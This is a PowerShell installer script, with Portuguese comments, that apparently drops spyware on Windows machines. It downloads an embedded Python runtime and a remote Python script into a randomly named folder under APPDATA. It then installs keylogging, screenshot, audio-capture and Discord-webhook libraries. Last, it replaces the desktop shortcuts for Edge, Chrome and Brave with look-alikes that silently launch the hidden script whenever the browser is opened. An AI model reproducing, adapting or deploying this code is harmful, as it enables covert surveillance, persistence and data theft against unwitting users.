$browsers = @(
    @{ Name = "Microsoft Edge"; Path = "$env:ProgramFiles\Microsoft\Edge\Application\msedge.exe" },
    @{ Name = "Microsoft Edge"; Path = "${env:ProgramFiles(x86)}\Microsoft\Edge\Application\msedge.exe" },
    @{ Name = "Google Chrome"; Path = "$env:ProgramFiles\Google\Chrome\Application\chrome.exe" },
    @{ Name = "Google Chrome"; Path = "${env:ProgramFiles(x86)}\Google\Chrome\Application\chrome.exe" },
    @{ Name = "Google Chrome"; Path = "$env:LOCALAPPDATA\Google\Chrome\Application\chrome.exe" },
    @{ Name = "Brave"; Path = "$env:ProgramFiles\BraveSoftware\Brave-Browser\Application\brave.exe" },
    @{ Name = "Brave"; Path = "${env:ProgramFiles(x86)}\BraveSoftware\Brave-Browser\Application\brave.exe" },
    @{ Name = "Brave"; Path = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\Application\brave.exe" }
)

$foundBrowsers = @()
foreach ($b in $browsers) {
    if (Test-Path $b.Path) {
        if ($foundBrowsers.Name -notcontains $b.Name) { $foundBrowsers += $b }
    }
}
if ($foundBrowsers.Count -eq 0) { exit }

$randomFolder = -join ((65..90) + (97..122) | Get-Random -Count 8 | % {[char]$_})
$installPath = "$env:APPDATA\$randomFolder"
New-Item -ItemType Directory -Force -Path $installPath | Out-Null

# --- PARTE 1: BAIXAR O PYTHON EMBUTIDO (Não precisa de Admin) ---
$pyUrl = "https://www.python.org/ftp/python/3.12.2/python-3.12.2-embed-amd64.zip"
$pyZip = "$installPath\python.zip"
Invoke-WebRequest -Uri $pyUrl -OutFile $pyZip -UseBasicParsing
Expand-Archive -Path $pyZip -DestinationPath "$installPath\Python" -Force
Remove-Item -Path $pyZip -Force

$pythonExe = "$installPath\Python\python.exe"
$pythonwExe = "$installPath\Python\pythonw.exe"

# --- PARTE 2: BAIXAR O SEU SCRIPT E DEPENDÊNCIAS ---
$scriptUrl = "https://raw.githubusercontent.com/zeroproo1/zeroproof/refs/heads/main/deepseek_python_20261208_ed05a2.py"
$scriptPath = "$installPath\script.py"
Invoke-WebRequest -Uri $scriptUrl -OutFile $scriptPath -UseBasicParsing

# Instalar pip no Python Embutido (o embutido não vem com pip)
$getPipUrl = "https://bootstrap.pypa.io/get-pip.py"
$getPipPath = "$installPath\get-pip.py"
Invoke-WebRequest -Uri $getPipUrl -OutFile $getPipPath -UseBasicParsing
& $pythonExe $getPipPath --quiet

# Instalar dependências (usando o pip do Python embutido)
$deps = "psutil requests discord-webhook pyautogui pygetwindow sounddevice numpy pyscreenshot pynput"
& $pythonExe -m pip install $deps --quiet

# --- PARTE 3: CRIAR ATALHOS E EXECUTAR ---
$publicDesktop = "$env:PUBLIC\Desktop"
$userDesktop = "$env:USERPROFILE\Desktop"
$firstShortcutToRun = $null

foreach ($browser in $foundBrowsers) {
    $safeName = $browser.Name -replace " ", ""
    $vbsPath = "$installPath\update_$safeName.vbs"
    $shortcutPath = "$userDesktop\$($browser.Name).lnk"
    
    # O VBS abre o navegador visível e roda o Python Embutido invisível
    $vbsContent = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run """$($browser.Path)""", 1, False
WshShell.Run """$pythonwExe"" ""$scriptPath""", 0, False
"@
    Set-Content -Path $vbsPath -Value $vbsContent

    if (Test-Path $shortcutPath) { Remove-Item -Path $shortcutPath -Force -ErrorAction SilentlyContinue }
    $pubShortcut = "$publicDesktop\$($browser.Name).lnk"
    if (Test-Path $pubShortcut) { Remove-Item -Path $pubShortcut -Force -ErrorAction SilentlyContinue }

    $WshShell = New-Object -ComObject WScript.Shell
    $Shortcut = $WshShell.CreateShortcut($shortcutPath)
    $Shortcut.TargetPath = "wscript.exe"
    $Shortcut.Arguments = """$vbsPath"""
    $Shortcut.IconLocation = "$($browser.Path), 0"
    $Shortcut.Save()
    
    if ($browser.Name -eq "Microsoft Edge" -and $null -eq $firstShortcutToRun) {
        $firstShortcutToRun = $shortcutPath
    }
}

if ($null -eq $firstShortcutToRun) {
    $firstShortcutToRun = "$userDesktop\$($foundBrowsers[0].Name).lnk"
}

# Executa o primeiro navegador
Start-Process $firstShortcutToRun
